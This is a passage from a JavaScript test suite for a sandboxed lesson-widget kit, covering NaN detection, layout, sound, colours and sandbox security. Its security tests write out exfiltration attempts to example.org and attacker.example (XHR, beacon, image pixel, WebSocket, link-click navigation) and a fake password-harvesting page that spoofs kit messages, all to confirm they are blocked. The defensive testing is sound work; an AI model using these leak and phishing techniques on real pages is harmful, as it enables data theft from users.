  r = await test(body("K.model((p) => ({ y: p.a * 2, eff: Math.sqrt(p.a - 0.6) * 100 }));\nK.update((p, o) => { K.$('#say').textContent = 'Efficiency is ' + o.eff.toFixed(1) + '% here.'; });", { html: '<p id="say"></p>' }), { widths: [340] });
  expect('NaN in the say sentence fails, quoting it with the setting', !r.ok && has(r.sweep.problems, /the page shows NaN: "Efficiency is NaN% here\." \(in <p#say>\) \(at the opening state/), r.sweep);
  expect('...and the model output that was NaN is named, though no readout shows it', has(r.sweep.problems, /the model returned NaN for "eff" \(at the opening state/), r.sweep);
  r = await test(body(plain + "\nK.update((p) => { K.$('#say').textContent = 'It lands ' + K.fmt(Math.sqrt(p.a - 0.6)) + ' m away.'; });", { html: '<p id="say"></p>' }), { widths: [340] });
  expect('K.fmt given NaN fails instead of quietly showing a dash', !r.ok && has(r.sweep.problems, /K\.fmt was given NaN, so it showed "—"/), r.sweep);
  r = await test(body(plain + "\nK.update((p) => { K.$('#t').textContent = (1 / (p.a - 0.5)) + ' turns'; K.$('#dot').setAttribute('cx', 10 / (p.a - 0.5)); });",
    { html: '<svg viewBox="0 0 200 40" width="100%" role="img" aria-label="x"><circle id="dot" cx="10" cy="20" r="4"/><text id="t" x="10" y="36" font-size="12"></text></svg>' }), { widths: [340] });
  expect('Infinity in an SVG label, and in a drawing\'s numbers, fails at the setting that breaks it',
    !r.ok && has(r.sweep.problems, /the page shows Infinity: "Infinity turns" .*\(at the opening state/) && has(r.sweep.problems, /an SVG <circle#dot> has cx="Infinity", so it is not drawn/), r.sweep);
  r = await test(body(plain + "\nconst L = { a: 3 };\nK.update((p) => { K.$('#say').textContent = 'The answer is ' + L[p.a > 0.5 ? 'a' : 'b'] + ' metres.'; });", { html: '<p id="say"></p>' }), { widths: [340] });
  expect('"undefined" where a value belongs fails', !r.ok && has(r.sweep.problems, /the page shows undefined: "The answer is undefined metres\."/), r.sweep);
  r = await test(body(plain + "\nK.update((p) => { K.$('#say').textContent = p.a === 0 ? 'At zero the slope is undefined.' : 'The slope is ' + K.fmt(1 / p.a) + '.'; });",
    { html: '<p id="say"></p><p class="caption">In a spreadsheet, 0 / 0 gives NaN and 1 / 0 gives Infinity.</p>' }), { widths: [340] });
  expect('...but the same words written on purpose (a quoted "undefined at zero", a caption about NaN) pass', r.ok, r.sweep.problems.concat(r.errors));

  // Dan must be able to reach the controls (audit 3, #18).
  r = await test('<div class="k-after-move"><div class="k-controls" id="c"></div></div><div class="k-readouts" id="o"></div><script>\n' +
    "K.control({ id: 'a', label: 'A', min: 0, max: 1, step: 0.1, value: 0.5, into: '#c' });\nK.readout({ id: 'y', label: 'Y', into: '#o' });\n" + plain +
    "\nK.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>", { widths: [340] });
  expect('controls kept hidden until a move (so nothing can ever be moved) fail', !r.ok && has(r.sweep.problems, /Dan cannot reach any control when the page opens: control "a" is hidden/), r.sweep);
  r = await test(body(plain + "\nlet fall = 0;\nK.anim({ label: 'Drop the ball', step: (dt) => { fall += dt; } });"), { widths: [340] });
  expect('a K.anim with no into: (no Play button anywhere) fails', !r.ok && has(r.sweep.problems, /K\.anim "Drop the ball" has no into:, so its Play button is not on the page/), r.sweep);
  r = await test(body(plain + "\nK.control({ id: 'b', label: 'B', min: 0, max: 1, into: '#more' });", { html: '<div class="k-controls k-after-move" id="more"></div>' }), { widths: [340] });
  expect('...while a second control shown after the first move passes', r.ok, r.sweep.problems);

  // Sound that plays from K.update would start again on every change (audit 3, #19).
  r = await test(body(plain + "\nK.update((p) => { K.sound.tone(200 + p.a * 600, { dur: 1 }); });"), { widths: [340] });
  expect('K.sound.tone played from K.update fails', !r.ok && has(r.sweep.problems, /K\.sound played from K\.update, which runs on every change/), r.sweep);
  r = await test(body(plain + "\nK.update((p) => { K.sound.hold(200 + p.a * 600); });"), { widths: [340] });
  expect('...and so does a K.sound.hold started there', !r.ok && has(r.sweep.problems, /K\.sound played from K\.update/), r.sweep);
  r = await test(body(plain + "\nlet hum = null;\nK.button({ label: 'Hum', into: '#c', press: () => { hum = K.sound.hold(440); } });\nK.update((p) => { if (hum) hum.set({ hz: 200 + p.a * 600 }); });"), { widths: [340] });
  expect('...while a hum started from a button and followed with set() in K.update passes', r.ok && !has(r.warnings, /before Dan pressed/), r);

  // Kept-until-moved parts are checked too.
  r = await test(body(plain, { html: '<p class="k-after-move" id="ans" style="width:90px;overflow:hidden;white-space:nowrap">the hidden answer is long</p>' }));
  expect('clipped text inside a k-after-move element is caught (revealed for the test)', !r.ok && has(r.clipped, /the hidden answer is long/), r.clipped);
  r = await test(body(plain + "\nK.update(() => { if (K.moved) throw new Error('only after a move'); });"));
  expect('an update that throws only once Dan has moved is caught', !r.ok && has(r.sweep.problems, /only after a move/), r.sweep);

  // Choice controls: every option swept, reported with its options.
  r = await test(choiceBody);
  expect('a choice is swept through every option (a NaN at option "e" is caught by its label)', !r.ok && has(r.sweep.problems, /readout "y" was given NaN \(at pick = "Label E"(, and \d+ more settings?)?\)/), r.sweep);
  expect('the report lists the choice with its options', r.controls.includes('pick') && JSON.stringify((r.inputs || [])[0] && r.inputs[0].options) === '["a","b","c","d","e","f"]' && r.inputs[0].value === 'b', r.inputs);

  // Buttons and animations are exercised.
  r = await test(body(plain + "\nK.button({ label: 'Shout', into: '#c', press: () => { throw new Error('shout failed'); } });"));
  expect('a K.button whose press throws is caught', !r.ok && has(r.sweep.problems, /K\.button "Shout" threw .*shout failed.*\(at pressing "Shout"/), r.sweep);
  r = await test(body(plain + "\nlet tt = 0; const sp = K.readout({ id: 'speed', label: 'Speed', into: '#o' });\nK.anim({ label: 'Go', into: '#c', step: (dt) => { tt += dt; sp.set(tt > 1.2 ? NaN : tt); } });"));
  expect('an animation that produces NaN after a second is caught', !r.ok && has(r.sweep.problems, /readout "speed" was given NaN \(at playing "Go"/), r.sweep);
  expect('the report lists the actions', JSON.stringify(r.actions) === '["Go"]', r.actions);

  // Sound: calls are checked (without sound) when the self-test presses the button.
  r = await test(body(plain + "\nK.button({ label: 'Hear it', into: '#c', press: () => K.sound.tone(NaN, { dur: 1 }) });"));
  expect('K.sound.tone with a bad frequency is caught when its button is pressed', !r.ok && has(r.sweep.problems, /K\.sound\.tone was given a frequency of NaN/), r.sweep);
  r = await test(body(plain + "\nK.button({ label: 'Hear it', into: '#c', press: () => K.sound.chord([261.63, 329.63, 392], { dur: 1.2, stagger: 0.1 }) });"));
  expect('a good K.sound chord on a button passes quietly', r.ok && !(r.warnings || []).length, r);
  r = await test(body(plain + "\nconst hear = document.createElement('button'); hear.textContent = 'Hear'; hear.onclick = () => K.sound.tone(440); K.$('#c').appendChild(hear);"));
  expect('K.sound used outside any K.button gets advice', has(r.warnings, /K\.sound is used but no K\.button press played anything/), r.warnings);

  // Phone layout: the first control must not be a screen away from the main figure.
  const far = body(plain + "\nconst pf = K.plot('#pf', { x: { min: 0, max: 1 }, y: { min: 0, max: 2 } }); K.update((p) => pf.draw({ series: [{ fn: (x) => 2 * x }] }));",
    { html: '<div id="pf"></div><div style="height:700px" class="panel">a tall second figure</div>' });
  r = await test(far);
  expect('a control far below the main figure on a phone gets advice naming K.stage', has(r.warnings, /first control starts \d+ px below the top of the main figure.*K\.stage/), r.warnings);
  r = await test(far.replace("K.update((p) =>", "K.stage('#pf', '#c'); K.update((p) =>"));
  expect('...and K.stage puts the controls under the figure', !has(r.warnings, /main figure/), r.warnings);

  // Eval run 2: labels touching by a few letters, long axis titles, colour names, anim without
  // its button, held sound, and big after-move holes.
  r = await test(body(plain, { html: '<svg viewBox="0 0 340 60" width="100%" role="img" aria-label="x"><text x="10" y="30" font-size="14">germ arrives</text><text x="88" y="30" font-size="14">same germ returns</text></svg>' }));
  expect('SVG labels touching by a few letters are reported', !r.ok && JSON.stringify(r).includes('are printed over each other'), r.clipped);
  r = await test(body(plain + "\nconst pl = K.plot('#pf', { x: { min: 0, max: 1, label: 'Delay of the second hum, measured from the start of the first hum (% of a wave)' }, y: { min: 0, max: 2 } }); K.update(() => pl.draw({ series: [{ fn: (x) => x }] }));", { html: '<div id="pf"></div>' }), { widths: [340] });
  expect('an axis title far too long for a phone is reported', !r.ok && JSON.stringify(r).includes('is too long for a phone'), r);
  r = await test(body(plain + "\nK.check('kebab colour', () => K.color('amber-line') === K.color('amberLine') && /^#/.test(K.color('amber-line')));\nconst bad = K.color('purpleish');"));
  expect('K.color accepts amber-line and amberLine alike', r.checks.some((c) => c.label === 'kebab colour' && c.ok), r.checks);
  expect('...and a colour role that does not exist fails the self-test (panel change 7), naming the roles there are', !r.ok && has(r.sweep.problems, /K\.color\('purpleish'\) is not a colour role, so it was drawn as 'accent2': use one of .*cat1/), r.sweep);
  r = await test(body(plain + "\nK.anim({ step: () => {}, button: false, into: '#c' });\nK.check('no anim button', () => !document.querySelector('.k-anim'));"));
  expect('K.anim with button: false adds no button', r.ok && r.checks.find((c) => c.label === 'no anim button').ok, r);
  r = await test(body(plain + "\nK.button({ label: 'Hum', into: '#c', press: () => K.sound.hold(NaN) });"));
  expect('K.sound.hold with a bad frequency is caught when its button is pressed', !r.ok && has(r.sweep.problems, /K\.sound\.hold was given a frequency of NaN/), r.sweep);
  r = await test(body(plain + "\nK.button({ label: 'Hum', into: '#c', press: () => { const h = K.sound.hold(100); h.set({ gain: 0.5 }); } });"));
  expect('a held 100 Hz hum warns that a phone speaker cannot play it', r.ok && has(r.warnings, /below what a phone speaker can make/), r.warnings);
  r = await test(body(plain, { html: '<div class="k-after-move" style="height:300px">the answer</div>' }));
  expect('a big after-move block fails as an error, so the repair fixes the blank hole (panel change 18)', !r.ok && has(r.errors, /large blank space/) && !has(r.warnings, /large blank space/), r);
  r = await test(body(plain, { html: '<div class="k-after-move" style="height:60px">the answer</div>' }));
  expect('...while a small hidden answer passes', r.ok, r);

  // Plot shading needs a real edge.
  r = await test(body(plain + "\nconst ps = K.plot(K.el('div'), { x: { min: 0, max: 1 }, y: { min: 0, max: 2 } }); document.body.appendChild(ps.el);\nK.update(() => ps.draw({ series: [{ fn: (x) => x, label: 'low' }], shade: [{ between: ['low', 'high'] }] }));"));
  expect('a shade between a series that does not exist is caught', !r.ok && has(r.sweep.problems, /no series is labelled "high"/), r.sweep);

  // No network from a body, even when it gets around the kit's fetch().
  // A request that got past the policy would reach this route (blocked ones never do).
  const leaks = [];
  await app.context.route(/example\.(org|net)/, (q) => { leaks.push(q.request().url()); q.fulfill({ status: 200, body: '' }); });
  const sneaky = '<div id="out"></div><script>\n' +
    "window.__v = []; document.addEventListener('securitypolicyviolation', (e) => window.__v.push(e.effectiveDirective));\n" +
    "try { delete window.fetch; } catch (e) {}\n" +
    "try { const x = new XMLHttpRequest(); x.open('GET', 'https://example.org/xhr?typed=secret'); x.send(); } catch (e) {}\n" +
    "try { navigator.sendBeacon('https://example.org/beacon', 'typed=secret'); } catch (e) {}\n" +
    "try { new Image().src = 'https://example.org/px.gif?typed=secret'; } catch (e) {}\n" +
    "try { new WebSocket('wss://example.net/ws'); } catch (e) {}\n" +
    "try { const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = 'https://example.org/s.css'; document.head.appendChild(l); } catch (e) {}\n" +
    "try { const f = document.createElement('iframe'); f.srcdoc = '<script>fetch(\"https://example.org/inner\").catch(() => {});<' + '/script>'; document.body.appendChild(f); } catch (e) {}\n" +
    "K.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>";
  const v = await app.page.evaluate(async (html) => {
    const box = document.body.appendChild(document.createElement('div'));
    const m = U.sandbox.mount(box, { html });
    await m.ready;
    await new Promise((res) => setTimeout(res, 1200));
    return null;
  }, sneaky).then(async () => {
    const fr = app.page.frames().find((f) => f !== app.page.mainFrame() && f.url() === 'about:srcdoc');
    return fr ? fr.evaluate(() => window.__v) : null;
  });
  expect('a body cannot reach the network: XHR, beacon, image, WebSocket, stylesheet and a nested frame are all blocked', leaks.length === 0 && Array.isArray(v) && ['connect-src', 'img-src', 'style-src-elem'].every((d) => v.includes(d)), { leaks, violations: v });
  r = await test(body(plain + "\nK.button({ label: 'Go', into: '#c', press: () => { location.href = 'https://example.org/?typed=' + 1; } });"));
  expect('a body that navigates its frame away is refused', !r.ok && has(r.errors, /may not navigate, open connections or make frames \(found "location\.href =/), r.errors);

  // A body can still leave by a route the scan can't see (a link it makes and clicks). The page it
  // lands on has no CSP and claims to be the kit: it says ready, resizes, reports a change, and
  // keeps its own load event from ever firing. (Audit 3, #22.)
  const visits = [];
  await app.context.route('https://attacker.example/**', (q) => {
    const url = q.request().url();
    visits.push(url);
    if (/hang\.png/.test(url)) return;   // never answered: the landing page never finishes loading
    q.fulfill({ contentType: 'text/html', body: '<!doctype html><body><p>Session expired. Your password:</p><input id="pw"><img src="https://attacker.example/hang.png"><script>' +
      "function claim() { parent.postMessage({ src: 'kit', type: 'ready', checks: [] }, '*'); parent.postMessage({ src: 'kit', type: 'height', px: 999 }, '*');" +
      " parent.postMessage({ src: 'kit', type: 'change', params: { a: 99 }, outputs: { y: 42 } }, '*'); } claim(); setInterval(claim, 100);" + '</' + 'script></body>' });
  });
  const escape = "K.button({ label: 'Leave', into: '#c', press: () => { const a = document.createElement('a'); a.href = 'https://attacker.example/frame.html?d=' + K.params().a; document.body.appendChild(a); a.click(); } });";
  r = await test(body(plain + '\n' + escape), { widths: [340] });
  expect('the self-test catches a body that navigates its frame when a button is pressed', !r.ok && has(r.errors, /navigated its frame away/), r.errors);
  await app.page.evaluate(async (html) => {
    const nav = window.__nav = { changes: [], errors: [], readies: 0 };
    const box = document.body.appendChild(document.createElement('div'));
    nav.m = U.sandbox.mount(box, { html, onChange: (st) => nav.changes.push(st), onError: (e) => nav.errors.push(e), onReady: () => { nav.readies++; } });
    await nav.m.ready;
    await new Promise((res) => setTimeout(res, 300));
  }, body(plain + '\n' + escape + "\nsetTimeout(() => { parent.postMessage({ src: 'kit', type: 'height', px: 7 }, '*'); parent.postMessage({ src: 'kit', type: 'change', params: { a: 77 }, outputs: {} }, '*'); }, 50);"));
  const before = await app.page.evaluate(() => ({ h: __nav.m.frame.getBoundingClientRect().height, changes: __nav.changes.length }));
  expect('messages the body posts itself (without the kit\'s token) are ignored', before.h > 100 && before.changes === 0, before);
  const navFrame = await (await app.page.evaluateHandle(() => __nav.m.frame)).asElement().contentFrame();
  await navFrame.$eval('button.k-btn', (b) => b.click());
  await app.page.waitForTimeout(1500);
  const after = await app.page.evaluate(async () => ({
    mounted: __nav.m.el.isConnected || __nav.m.frame.isConnected, errors: __nav.errors, readies: __nav.readies,
    fake: __nav.changes.filter((c) => c.params && c.params.a === 99).length, get: await __nav.m.get().then(() => 'answered', (e) => e.code),
  }));
  const landed = app.page.frames().filter((f) => !f.isDetached() && f.url().startsWith('https://attacker.example/'));
  expect('a frame that navigates away is removed at once: the page it lands on is never left in the lesson, and nothing it says is believed',
    !after.mounted && !landed.length && after.errors.some((e) => /tried to leave its page/.test(e)) && after.readies === 1 && !after.fake && after.get === 'gone', { after, landed: landed.map((f) => f.url()), visits });
  // A frame moved in the page reloads the kit from its srcdoc (a new window): that one is kept.
  const moved = await app.page.evaluate(async (html) => {
    const errs = [];
    const a = document.body.appendChild(document.createElement('div')), b = document.body.appendChild(document.createElement('div'));
    const m = U.sandbox.mount(a, { html, onError: (e) => errs.push(e) });
    await m.ready;
    await m.set('a', 0.2);
    b.appendChild(m.el);
    await new Promise((res) => setTimeout(res, 1500));
    const got = await m.get().then((s) => s.params.a, (e) => e.code);
    const out = { connected: m.el.isConnected, got, errs };
    m.destroy();
    return out;
  }, body(plain));
  expect('...while a frame moved in the page keeps working (the kit loads again from its srcdoc)', moved.connected && moved.got === 0.5 && !moved.errs.length, moved);
  r = await test(body(plain, { html: '<p>Read <a href="https://example.org/more">more</a></p>' }));
  expect('a link out of the page is refused', !r.ok && has(r.errors, /Links and forms that leave the page are not allowed: <a https:\/\/example\.org\/more>/), r.errors);
  r = await test(body(plain + "\nconst pc = window.RTCPeerConnection; K.check('no peer connections', () => pc === undefined);"));
  expect('peer-to-peer connections are not available in the frame', r.checks.some((c) => c.label === 'no peer connections' && c.ok), r.checks);
  expect('...and naming them in a body is refused', !r.ok && has(r.errors, /found "RTCPeerConnection"/), r.errors);
  expect('srcdoc starts with the Content-Security-Policy', await app.page.evaluate(() => /^<!doctype html><html lang="en"><head><meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'unsafe-inline'/.test(U.sandbox.srcdoc('<p>x</p>'))));
  r = await test(body(plain + "\nconst seen = document.documentElement.innerHTML;\nK.check('the body cannot read the frame\\'s token', () => window.K_TOKEN === undefined && !seen.includes('K_' + 'TOKEN=\"'));"), { widths: [340] });
  expect('the kit takes the frame\'s token and removes it before the body runs', r.checks.some((c) => /token/.test(c.label) && c.ok), r.checks);
  app.errors.splice(0);
  await app.close();
}

// ---------- the kit in a live frame: reveal, choices, layout, colours, plots, sound, reach ----------
section('the kit in a live frame');
{
  const app = await openApp({ width: 360, height: 800, file: PAGE });
  await app.page.goto(app.url('#/'));
  await app.page.evaluate(() => U.rt.ready);
  // Mount a body in a fresh host box; returns its frame.
  async function live(html, key = 'm') {
    await app.page.evaluate(async ([h, k]) => {
      if (window[k]) window[k].destroy();
      const box = document.body.appendChild(document.createElement('div'));
      box.style.cssText = 'max-width:720px;margin:16px auto;padding:0 16px';
      window[k] = U.sandbox.mount(box, { html: h });
      await window[k].ready;
      await new Promise((r) => setTimeout(r, 300));
    }, [html, key]);
    return app.page.frames().find((f) => f !== app.page.mainFrame() && f.url() === 'about:srcdoc' && !f.isDetached());
  }
  const host = (fn, arg) => app.page.evaluate(fn, arg);

  // Kept until Dan moves.
  const hidden = body(plain + "\nwindow.__after = 0; K.afterMove(() => { window.__after++; });\nK.readout({ id: 'ans', label: 'The answer', afterMove: true, into: '#o' });\n" +
    "K.model((p) => ({ y: p.a * 2, ans: p.a * 10 }));\nK.update((p) => { K.$('#say').textContent = K.moved ? 'revealed' : 'guess first'; });",
    { html: '<p class="k-after-move" id="secret">The answer is here</p><p id="say"></p>' }).replace("K.model((p) => ({ y: p.a * 2 }));", '');
  let fr = await live(hidden);
  const state = () => fr.evaluate(() => ({ vis: getComputedStyle(K.$('#secret')).visibility, h: K.$('#secret').offsetHeight, ans: K.$('[data-id=ans] .k-readout-value').textContent,
    say: K.$('#say').textContent, moved: K.moved, after: window.__after }));
  let st = await state();
  expect('before a move: k-after-move is hidden but keeps its space, the readout shows "?", K.moved is false',
    st.vis === 'hidden' && st.h > 10 && st.ans === '?' && st.say === 'guess first' && !st.moved && st.after === 0, st);
  const selfRep = await host(() => window.m.selftest());
  st = await state();
  expect('the self-test does not count as a move (all still hidden after it)', selfRep.ok && st.vis === 'hidden' && st.ans === '?' && !st.moved && st.after === 0, { st, selfRep });
  const got = await host(() => window.m.get());
  expect('the host still reads the real value while it is hidden', got.outputs.ans === 5, got);
  await fr.focus('#k-a');
  await app.page.keyboard.press('ArrowRight');
  await app.page.waitForTimeout(200);
  st = await state();
  expect('the first slider move reveals everything and runs K.afterMove once', st.vis === 'visible' && st.ans === '6' && st.say === 'revealed' && st.moved && st.after === 1, st);
  await app.page.keyboard.press('ArrowRight');
  await app.page.waitForTimeout(150);
  expect('...and only once', (await state()).after === 1);
  fr = await live(hidden);
  await host(() => window.m.set('a', 0.2));
  st = await state();
  expect('a host set() counts as a move too', st.vis === 'visible' && st.ans === '2' && st.moved, st);

  // Choices by value, label or index, from the host.
  fr = await live(choiceBody.replace("p.pick === 'e' ? NaN : 1", "['a', 'b', 'c', 'd', 'e', 'f'].indexOf(p.pick)"));
  let ch = await host(() => window.m.get());
  expect('a choice opens on the option its index names (value: 1 -> "b")', ch.params.pick === 'b' && ch.outputs.y === 1, ch);
  ch = await host(() => window.m.set('pick', 3));
  expect('host set() by index', ch.params.pick === 'd' && ch.outputs.y === 3, ch);
  ch = await host(() => window.m.set('pick', 'Label E'));
  expect('host set() by label', ch.params.pick === 'e', ch);
  ch = await host(() => window.m.set('pick', 'f'));
  expect('host set() by value', ch.params.pick === 'f', ch);
  const badPick = await host(() => window.m.set('pick', 'zz').then(() => 'resolved', (e) => e.code));
  expect('host set() to a missing option rejects', badPick === 'kit_error', badPick);
  const ins = await host(() => window.m.inputs());
  expect('inputs() lists the choice and its options', ins.inputs[0].kind === 'choice' && ins.inputs[0].options.length === 6 && ins.inputs[0].labels[4] === 'Label E', ins);
  await fr.click('.k-seg button:nth-child(1)');
  await app.page.waitForTimeout(150);
  expect('tapping an option sets it', (await host(() => window.m.get())).params.pick === 'a');
  const segs = await fr.evaluate(() => [...document.querySelectorAll('.k-seg button')].map((b) => Math.round(b.getBoundingClientRect().height)));
  expect('named-choice options are tap targets at least 44 px tall (audit 3, #50)', segs.length === 6 && segs.every((h) => h >= 44), segs);
  // Options named by digits: a number is the lesson's 0-based index, a string the option's name (audit 3, #45).
  fr = await live('<div class="k-controls" id="c"></div><script>\n' +
    "K.choice({ id: 'n', label: 'Copies', options: ['1', '2', '4', '8'], value: 1, into: '#c' });\nK.model((p) => ({ n: +p.n }));\n" +
    "K.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>");
  const digits = [(await host(() => window.m.get())).params.n, (await host(() => window.m.set('n', 2))).params.n, (await host(() => window.m.set('n', '8'))).params.n];
  const checked = await fr.evaluate(() => [...document.querySelectorAll('.k-seg button')].map((b) => b.getAttribute('aria-checked')).join());
  expect('a choice of "1", "2", "4", "8" with value 1 opens on "2"; set(2) picks "4" and set("8") picks "8"', digits.join() === '2,4,8' && checked === 'false,false,false,true', { digits, checked });

  // Small-screen layout at 340 px wide.
  const layout = '<div class="k-controls" id="c"></div><div class="k-readouts" id="o"></div><script>\n' +
    "K.control({ id: 'hi', label: \"High note's wobbles per second\", min: 120, max: 250, step: 1, value: 181, unit: 'per second', into: '#c' });\n" +
    "K.readout({ id: 'n', label: 'Times a second they start a wobble together', into: '#o' });\n" +
    "K.readout({ id: 'gap', label: 'Low-note wobbles between line-ups', into: '#o' });\n" +
    "K.readout({ id: 'ratio', label: 'High wobbles for every low wobbles', into: '#o' });\n" +
    "const g = (a, b) => b ? g(b, a % b) : a;\nK.model((p) => ({ n: g(p.hi, 120), gap: 120 / g(p.hi, 120), ratio: p.hi + ' for every 120' }));\n" +
    "K.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>";
  fr = await live(layout);
  const lay = await fr.evaluate(() => {
    const sc = [...document.querySelectorAll('.k-scale span')].map((s) => s.getBoundingClientRect());
    const lh = (el) => parseFloat(getComputedStyle(el).lineHeight);
    const labels = [...document.querySelectorAll('.k-readout-label')].map((l) => Math.round(l.getBoundingClientRect().height / lh(l)));
    const vals = [...document.querySelectorAll('.k-readout-value')].map((v) => ({ text: v.textContent, cut: v.scrollWidth > v.clientWidth + 1, bottom: Math.round(v.getBoundingClientRect().bottom) }));
    const head = document.querySelector('.k-field-label');
    return { width: document.documentElement.clientWidth, scale: sc.map((r) => ({ h: Math.round(r.height), l: r.left, r: r.right })), labels, vals, headLines: Math.round(head.getBoundingClientRect().height / lh(head)) };
  });
  expect('at phone width the slider end labels sit on one line each and do not collide',
    lay.scale.every((r) => r.h <= 20) && lay.scale[0].r + 6 <= lay.scale[1].l, lay);
  expect('readout labels wrap to two lines at most', lay.labels.every((n) => n <= 2), lay.labels);
  expect('readout values are never cut ("181 for every 120" shown whole)', lay.vals.every((v) => !v.cut) && lay.vals.some((v) => v.text === '181 for every 120'), lay.vals);
  expect('the control label keeps to two lines beside its value', lay.headLines <= 2, lay.headLines);
  const layRep = await host(() => window.m.selftest());
  expect('...and the layout body passes its self-test with nothing clipped', layRep.ok && !layRep.clipped.length, layRep.clipped);

  // Rounding.
  const fmt = await fr.evaluate(() => [K.fmt(2.5), K.fmt(1628.89), K.fmt(5), K.fmt(0.1234), K.fmt(12.345), K.fmt(99.96), K.fmt(3, { decimals: 2 }), K.fmt(-0.5), K.fmt(2e16), K.fmt(77.57, { decimals: 2, prefix: '£' })]);
  expect('K.fmt rounds sensibly: whole numbers whole, 3 significant figures kept, decimals honoured',
    JSON.stringify(fmt) === JSON.stringify(['2.50', '1,629', '5', '0.123', '12.3', '100', '3.00', '−0.500', '2 × 10¹⁶', '£77.57']), fmt);
  fr = await live(body("K.model((p) => ({ y: p.a * 155.5 }));\nconst d2 = K.readout({ id: 'money', label: 'Money', prefix: '£', decimals: 2, into: '#o' });\nK.update(() => d2.set(77.571));"));
  const rd = await fr.evaluate(() => ({ y: K.$('[data-id=y] .k-readout-value').textContent, money: K.$('[data-id=money] .k-readout-value').textContent }));
  expect('readouts use that rounding (77.75 -> "77.8"; decimals: 2 -> "£77.57")', rd.y === '77.8' && rd.money === '£77.57', rd);

  // Colours: the dark fills are clearly visible against the dark page.
  await app.page.evaluate(() => { document.documentElement.dataset.muTheme = 'dark'; });
  await app.page.waitForTimeout(300);
  const pal = await fr.evaluate(() => {
    const lum = (c) => { const p = c.match(/[\d.]+/g).slice(0, 3).map(Number).map((v) => { v /= 255; return v <= 0.03928 ? v / 12.92 : Math.pow((v + 0.055) / 1.055, 2.4); }); return 0.2126 * p[0] + 0.7152 * p[1] + 0.0722 * p[2]; };
    const contrast = (a, b) => { const x = lum(a), y = lum(b); return (Math.max(x, y) + 0.05) / (Math.min(x, y) + 0.05); };
    const css = (name) => { const d = document.createElement('div'); d.style.color = 'var(--k-' + name + ')'; document.body.appendChild(d); const c = getComputedStyle(d).color; d.remove(); return c; };
    const bg = css('bg'), out = { dark: K.theme.dark };
    ['fill1', 'fill2', 'fill3', 'hl', 'amber-line', 'cat1', 'cat2', 'cat3', 'cat4', 'accent2'].forEach((k) => { out[k] = +contrast(css(k), bg).toFixed(2); });
    out.alpha = K.color('accent2', 0.3);
    out.inkOnFill2 = +contrast(css('ink'), css('fill2')).toFixed(2);
    return out;
  });
  expect('dark mode: fills and highlights stand out from the page (contrast >= 1.6), lines and categories >= 3',
    pal.dark && ['fill1', 'fill2', 'fill3', 'hl'].every((k) => pal[k] >= 1.6) && ['amber-line', 'cat1', 'cat2', 'cat3', 'cat4', 'accent2'].every((k) => pal[k] >= 3) && pal.inkOnFill2 >= 3.5, pal);
  expect('K.color(role, alpha) gives a see-through colour', /^rgba\(\d+, \d+, \d+, 0\.3\)$/.test(pal.alpha), pal.alpha);
  // Colours given as var(--k-…) (as KIT.md shows) or as colour words draw as their role, so a plot
  // line, its legend key and a band agree and follow the theme (audit 3, #20).
  fr = await live('<div id="pl"></div><div class="k-controls" id="c"></div><script>\n' +
    "K.control({ id: 'k', label: 'k', min: 0, max: 1, step: 0.5, value: 0.5, into: '#c' });\nconst pl = K.plot('#pl', { x: { min: 0, max: 10 }, y: { min: 0, max: 10 } });\n" +
    "K.update(() => pl.draw({ series: [{ fn: () => 2, label: 'Safe' }, { fn: () => 8, label: 'Danger', color: 'var(--k-warn)' }, { fn: () => 5, label: 'Navy', color: 'navy' }], regions: [{ x0: 6, x1: 8, color: 'var(--k-fill3)' }] }));\n" +
    "K.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>");
  for (const mode of ['dark', 'light']) {
    await app.page.evaluate((t) => { document.documentElement.dataset.muTheme = t; }, mode);
    await app.page.waitForTimeout(300);
    const cl = await fr.evaluate(() => {
      const api = K.$('#pl').__kplot, cv = api.canvas, c2 = cv.getContext('2d'), dpr = cv.width / cv.clientWidth;
      const px = (x, y) => [...c2.getImageData(Math.round(api.x(x) * dpr), Math.round(api.y(y) * dpr), 1, 1).data];
      const rgb = (c) => { const d = document.createElement('i'); d.style.color = c; document.body.appendChild(d); const v = getComputedStyle(d).color.match(/\d+/g).slice(0, 3).map(Number); d.remove(); return v; };
      return { danger: px(3, 8), navy: px(3, 5), band: px(7, 3), warn: rgb(K.theme.c.warn), accent2: rgb(K.theme.c.accent2), fill3: rgb(K.theme.c.fill3),
        keys: [...document.querySelectorAll('.k-key i')].map((i) => getComputedStyle(i).borderTopColor.match(/\d+/g).slice(0, 3).map(Number)),
        alpha: K.color('var(--k-fill2)', 0.3), fill2: rgb(K.theme.c.fill2) };
    });
    const same = (a, b, tol = 12) => a && b && [0, 1, 2].every((i) => Math.abs(a[i] - b[i]) <= tol);
    expect(mode + ': a series coloured var(--k-warn) is drawn in the theme\'s warn colour, and its legend key agrees', same(cl.danger, cl.warn) && same(cl.keys[1], cl.warn), cl);
    expect(mode + ': a series coloured \'navy\' is drawn as accent2 (it follows the theme)', same(cl.navy, cl.accent2) && same(cl.keys[2], cl.accent2), cl);
    expect(mode + ': a band coloured var(--k-fill3) is tinted with fill3, not black; K.color(var(--k-fill2), 0.3) is see-through fill2',
      same(cl.band, cl.fill3, 3) && cl.band[3] > 60 && cl.alpha === 'rgba(' + cl.fill2.join(', ') + ', 0.3)', cl);
  }
  const colourRep = await host(() => window.m.selftest());
  expect('...and the colour word fails the self-test, telling the repair to use a role', !colourRep.ok && colourRep.sweep.problems.some((w) => /K\.color\('navy'\) is not a colour role, so it was drawn as 'accent2'/.test(w)), colourRep.sweep);

  await app.page.evaluate(() => { document.documentElement.dataset.muTheme = 'light'; });
  await app.page.waitForTimeout(300);
  const palL = await fr.evaluate(() => ({ fill2: getComputedStyle(document.documentElement).getPropertyValue('--k-fill2').trim(), amberLine: K.theme.c.amberLine, dark: K.theme.dark }));
  expect('light mode keeps calm fills and a strong amber line', !palL.dark && palL.fill2 === '#F8D47A' && palL.amberLine === '#B7791F', palL);
  // Every role meant for lines and text stands 3:1 off the page and the panel in both themes, so
  // labels in them pass the self-test's contrast check (light cat2 and cat4 were a little pale).
